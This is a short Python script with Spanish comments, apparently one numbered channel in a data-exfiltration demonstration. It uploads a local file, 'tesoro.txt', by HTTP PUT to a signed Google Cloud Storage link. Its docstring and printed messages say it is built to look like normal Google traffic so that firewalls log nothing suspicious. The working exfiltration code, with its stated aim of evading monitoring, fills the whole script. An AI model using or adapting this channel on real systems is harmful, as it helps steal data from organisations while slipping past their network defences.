#!/usr/bin/env python3
"""subir.py — Canal 2: entrega disfrazada de "una app más usando Google"

Sube tesoro.txt a Cloud Storage con un enlace firmado.
Sin usuarios, sin contraseñas: el enlace ES la llave (y muere en 1 hora).
Para cualquier firewall, esto es tráfico normal hacia Google.

Uso:  python3 subir.py "https://storage.googleapis.com/...enlace-firmado..."
"""
import http.client
import sys
from urllib.parse import urlparse

if len(sys.argv) < 2:
    print('uso: python3 subir.py "<enlace-firmado>"')
    sys.exit(1)

destino = urlparse(sys.argv[1])
contenido = open("tesoro.txt", "rb").read()

con = http.client.HTTPSConnection(destino.hostname, timeout=20)
con.request("PUT", destino.path + "?" + destino.query, body=contenido,
            headers={"Content-Type": "text/plain"})
respuesta = con.getresponse()

if respuesta.status in (200, 201):
    print(f"[+] {len(contenido)} bytes ya viven en storage.googleapis.com")
    print("[*] tu firewall registró… una app usando Google. Nada sospechoso.")
else:
    print(f"[!] respuesta {respuesta.status}: {respuesta.read().decode()[:200]}")
